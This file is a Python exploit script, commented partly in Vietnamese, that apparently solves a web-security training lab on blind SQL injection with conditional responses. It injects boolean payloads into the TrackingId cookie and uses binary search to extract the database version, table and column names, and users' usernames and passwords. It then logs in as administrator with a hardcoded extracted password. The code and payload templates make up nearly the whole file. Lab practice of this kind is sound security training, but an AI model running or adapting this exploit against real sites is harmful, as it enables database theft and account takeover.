# python sql_injection_solution_11.py -t https://0aa1001b03af451a806be42a00980096.web-security-academy.net/ --proxy http://127.0.0.1:8080

import requests
import re
import urllib.parse
import argparse
import urllib3
import string
from requests.adapters import HTTPAdapter
from urllib3.util.retry import Retry

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

class SQLInjectionExploit:
    def __init__(self, target_url, proxy=None):
        self.url = target_url.rstrip('/')
        self.session = requests.Session()
        self.original_tracking_id = ''
        self.original_session = ''
        self.domain = ''
        self.string_data = []
        # Retry tự động ở tầng urllib3 (KHÔNG sleep giữa các request)
        retry = Retry(
            total=3,
            backoff_factor=0.3,          # chỉ backoff KHI LỖI, không phải mọi request
            status_forcelist=[500, 502, 503, 504],
            allowed_methods=["*"]
        )
        adapter = HTTPAdapter(
            pool_connections=100,
            pool_maxsize=100,
            max_retries=retry
        )
        self.session.mount('http://', adapter)
        self.session.mount('https://', adapter)

        if proxy:
            print(f"[*] Proxy Traffic: {proxy}")
            self.session.proxies = {
                "http": proxy,
                "https": proxy
            }
            # Bắt buộc tắt xác minh SSL khi dùng Proxy (Burp)
            self.session.verify = False

    def extract_csrf_token(self, html_text):
        """This function extract csrf token"""
        match = re.findall(r"(?<=name=\"csrf\"\svalue=\")[^\"]+", html_text)
        if match:
            return match[0]
        return None

    def fetch_url(self):
        url = self.url + "/"
        self.session.get(url=url)

        self.original_tracking_id = self.session.cookies['TrackingId']
        self.original_session = self.session.cookies['session']
        self.domain = self.session.cookies.list_domains()[0] if self.session.cookies.list_domains() else None
        
        print(f"[*] Original TrackingId: {self.original_tracking_id} and session: {self.original_session}")
        print(f"[!] DEBUG: {self.domain}")

    def find_string_length_data(self, query):
        url = self.url + "/"

        # Vòng lặp để kiểm tra xem độ dài của chuỗi
        i = 1
        while True:
            payload = f"{self.original_tracking_id}' AND ({query}) >= {i} --"
            print(f"[!] DEBUG: {payload}")
            # Ghi đè trực tiếp vào session cookies
            self.session.cookies.set('TrackingId', payload, domain=self.domain)
            self.session.cookies.set('session', self.original_session, domain=self.domain)
            
            res = self.session.get(url=url)
            
            if "Welcome back!" not in res.text:
                length = i - 1
                print(f"[*] Length = {length}")
                return length
            i += 1

    def brute_force_data(self, string_length, query):
        self.string_data = []
        url = self.url + "/"

        for i in range(1, string_length + 1):
            low, high = 32, 126          # printable ASCII range
            while low <= high:
                mid = (low + high) // 2

                payload = f"{self.original_tracking_id}' AND ASCII(SUBSTRING(({query}), {i}, 1)) > {mid} --"
                print(f"[!] DEBUG: {payload}")
                self.session.cookies.set('TrackingId', payload, domain=self.domain)
                self.session.cookies.set('session', self.original_session, domain=self.domain)
                res = self.session.get(url=url, timeout=10)
                if "Welcome back!" in res.text:
                    low = mid + 1        # ký tự > mid
                else:
                    high = mid - 1       # ký tự <= mid
            self.string_data.append(chr(low))
            print(f"[+] Position {i}: {chr(low)} -> {''.join(self.string_data)}")
        return ''.join(self.string_data)

    def login(self, username, password):
        login_url = f"{self.url}/login"
        print(f"\n[*] Step 1: fetch url: {login_url} to get csrf token.")

        res = self.session.get(login_url)
        csrf_token = self.extract_csrf_token(res.text)

        if not csrf_token:
            print("[-] ERROR: Cannot found CSRF Token in Login page.")
            return False

        print(f"[*] Login with username: {username} and password: {password}")
        data = {
            "username": username,
            "password": password,
            "csrf": csrf_token
        }

        res_post = self.session.post(login_url, data=data)
        if "Log out" in res_post.text or "My account" in res_post.text:
            print("[+] Login successfully!")
            return True

        print("[-] Login failed!")
        return False


def main():
    parser = argparse.ArgumentParser(description="Lab: Blind SQL injection with conditional responses")
    parser.add_argument("-t", "--target", required=True, help="Target URL (e.g. https://xxx.web-security-academy.net)")
    parser.add_argument("--proxy", default=None, help="Proxy URL (e.g. http://127.0.0.1:8080)")
    args = parser.parse_args()
    
    exploit_bot = SQLInjectionExploit(args.target, args.proxy)
    exploit_bot.fetch_url()
    print(f"\n[*] Results exploit")

    """
    1. Check database version length
    Template
    j0THKMWIVpGuYfgD' AND (query) >= 1 --;
    Query
    LENGTH(version())
    Full query
    TrackingId=j0THKMWIVpGuYfgD' AND (LENGTH(version())) >= 1 --;
    """

    # database_version_length = exploit_bot.find_string_length_data(query=f"LENGTH(version())")
    # print(f"[*] Database version length: {database_version_length}")

    """
    1. Extract database version data
    Template
    j0THKMWIVpGuYfgD' AND ASCII(SUBSTRING((query), 1, 1)) > 32 --;
    Query
    version()
    Full query
    TrackingId=j0THKMWIVpGuYfgD' AND ASCII(SUBSTRING((version()), 1, 1)) > 32 --;
    """

    # data = exploit_bot.brute_force_data(query=f"version()", string_length=database_version_length)
    # print(f"[*] Database version: {data}")

    """
    2. Check database tables name concat string length
    Template
    j0THKMWIVpGuYfgD' AND (query) >= 1 --;
    Query
    SELECT LENGTH(STRING_AGG(table_name, ', ')) FROM information_schema.tables WHERE table_catalog=current_database() AND table_schema='public'
    Full query
    TrackingId=j0THKMWIVpGuYfgD' AND (SELECT LENGTH(STRING_AGG(table_name, ', ')) FROM information_schema.tables WHERE table_catalog=current_database() AND table_schema='public') >= 1 --;
    """

    # tables_name_length = exploit_bot.find_string_length_data(query=f"SELECT LENGTH(STRING_AGG(table_name, ', ')) FROM information_schema.tables WHERE table_catalog=current_database() AND table_schema='public'")
    # print(f"[*] Tables name length: {tables_name_length}")

    """
    2. Extract tables name concat string data
    Template
    j0THKMWIVpGuYfgD' AND ASCII(SUBSTRING((query), 1, 1)) > 32 --;
    Query
    SELECT STRING_AGG(table_name, ', ') FROM information_schema.tables WHERE table_catalog=current_database() AND table_schema='public'
    Full query
    TrackingId=j0THKMWIVpGuYfgD' AND ASCII(SUBSTRING((SELECT STRING_AGG(table_name, ', ') FROM information_schema.tables WHERE table_catalog=current_database() AND table_schema='public'), 1, 1)) > 32 --;
    """

    # tables_name_data = exploit_bot.brute_force_data(query=f"SELECT STRING_AGG(table_name, ', ') FROM information_schema.tables WHERE table_catalog=current_database() AND table_schema='public'", string_length=tables_name_length)
    # print(f"[*] Tables name: {tables_name_data}")

    """
    3. Check database column name concat string length table users
    Template
    j0THKMWIVpGuYfgD' AND (query) >= 1 --;
    Query
    SELECT LENGTH(STRING_AGG(column_name, ', ')) FROM information_schema.columns WHERE table_catalog=current_database() AND table_schema='public' AND table_name='users'
    Full query
    TrackingId=j0THKMWIVpGuYfgD' AND (SELECT LENGTH(STRING_AGG(column_name, ', ')) FROM information_schema.columns WHERE table_catalog=current_database() AND table_schema='public' AND table_name='users') >= 1 --;
    """

    # columns_name_length = exploit_bot.find_string_length_data(query=f"SELECT LENGTH(STRING_AGG(column_name, ', ')) FROM information_schema.columns WHERE table_catalog=current_database() AND table_schema='public' AND table_name='users'")
    # print(f"[*] Columns name length: {columns_name_length}")

    """
    3. Extract columns name concat string data table users
    Template
    j0THKMWIVpGuYfgD' AND ASCII(SUBSTRING((query), 1, 1)) > 32 --;
    Query
    SELECT STRING_AGG(column_name, ', ') FROM information_schema.columns WHERE table_catalog=current_database() AND table_schema='public' AND table_name='users'
    Full query
    TrackingId=j0THKMWIVpGuYfgD' AND ASCII(SUBSTRING((SELECT STRING_AGG(column_name, ', ') FROM information_schema.columns WHERE table_catalog=current_database() AND table_schema='public' AND table_name='users'), 1, 1)) > 32 --;
    """

    # columns_name_data = exploit_bot.brute_force_data(query=f"SELECT STRING_AGG(column_name, ', ') FROM information_schema.columns WHERE table_catalog=current_database() AND table_schema='public' AND table_name='users'", string_length=columns_name_length)
    # print(f"[*] Columns name: {columns_name_data}")

    """
    4. Check data username, password concat string length table users
    Template
    j0THKMWIVpGuYfgD' AND (query) >= 1 --;
    Query
    SELECT LENGTH(STRING_AGG(username || '~' || password, ', ')) FROM users
    Full query
    TrackingId=j0THKMWIVpGuYfgD' AND (SELECT LENGTH(STRING_AGG(username || '~' || password, ', ')) FROM users) >= 1 --;
    """

    # data_length = exploit_bot.find_string_length_data(query=f"SELECT LENGTH(STRING_AGG(username || '~' || password, ', ')) FROM users")
    # print(f"[*] Data length: {data_length}")

    """
    Dùng với OFFSET 
    (SELECT LENGTH(STRING_AGG(username || '~' || password, ', ')) FROM (SELECT username, password FROM users LIMIT 1 OFFSET 0) AS sub)

    Bảng tính OFFSET
    User muốn lấy	OFFSET	    Query
    User thứ 1	    OFFSET 0	... LIMIT 1 OFFSET 0
    User thứ 2	    OFFSET 1	... LIMIT 1 OFFSET 1
    User thứ 3	    OFFSET 2	... LIMIT 1 OFFSET 2
    User thứ 4	    OFFSET 3	... LIMIT 1 OFFSET 3
    User thứ n	    OFFSET n-1	... LIMIT 1 OFFSET {n-1}
    """

    # data_length = exploit_bot.find_string_length_data(query=f"(SELECT LENGTH(STRING_AGG(username || '~' || password, ', ')) FROM (SELECT username, password FROM users LIMIT 1 OFFSET 0) AS sub)")
    # print(f"[*] Data length: {data_length}")

    """
    4. Extract data username, password concat string length table users
    Template
    j0THKMWIVpGuYfgD' AND ASCII(SUBSTRING((query), 1, 1)) > 32 --;
    Query
    SELECT STRING_AGG(username || '~' || password, ', ') FROM users
    Full query
    TrackingId=j0THKMWIVpGuYfgD' AND ASCII(SUBSTRING((SELECT STRING_AGG(username || '~' || password, ', ') FROM users), 1, 1)) > 32 --;
    """

    # data_users = exploit_bot.brute_force_data(query=f"SELECT STRING_AGG(username || '~' || password, ', ') FROM users", string_length=data_length)
    # print(f"[*] Data: {data_users}")

    """
    Dùng với OFFSET 
    (SELECT STRING_AGG(username || '~' || password, ', ') FROM (SELECT username, password FROM users LIMIT 1 OFFSET 0) AS sub)

    Bảng tính OFFSET
    User muốn lấy	OFFSET	    Query
    User thứ 1	    OFFSET 0	... LIMIT 1 OFFSET 0
    User thứ 2	    OFFSET 1	... LIMIT 1 OFFSET 1
    User thứ 3	    OFFSET 2	... LIMIT 1 OFFSET 2
    User thứ 4	    OFFSET 3	... LIMIT 1 OFFSET 3
    User thứ n	    OFFSET n-1	... LIMIT 1 OFFSET {n-1}
    """

    # data_users = exploit_bot.brute_force_data(query=f"(SELECT STRING_AGG(username || '~' || password, ', ') FROM (SELECT username, password FROM users LIMIT 1 OFFSET 0) AS sub)", string_length=34)
    # print(f"[*] Data: {data_users}")

    data_users = 'administrator~vmx8ut1m2fqvnfkbvfro'
    username = data_users.split('~')[0]
    password = data_users.split('~')[1]
    exploit_bot.login(username=username, password=password)

if __name__ == "__main__":
    main()
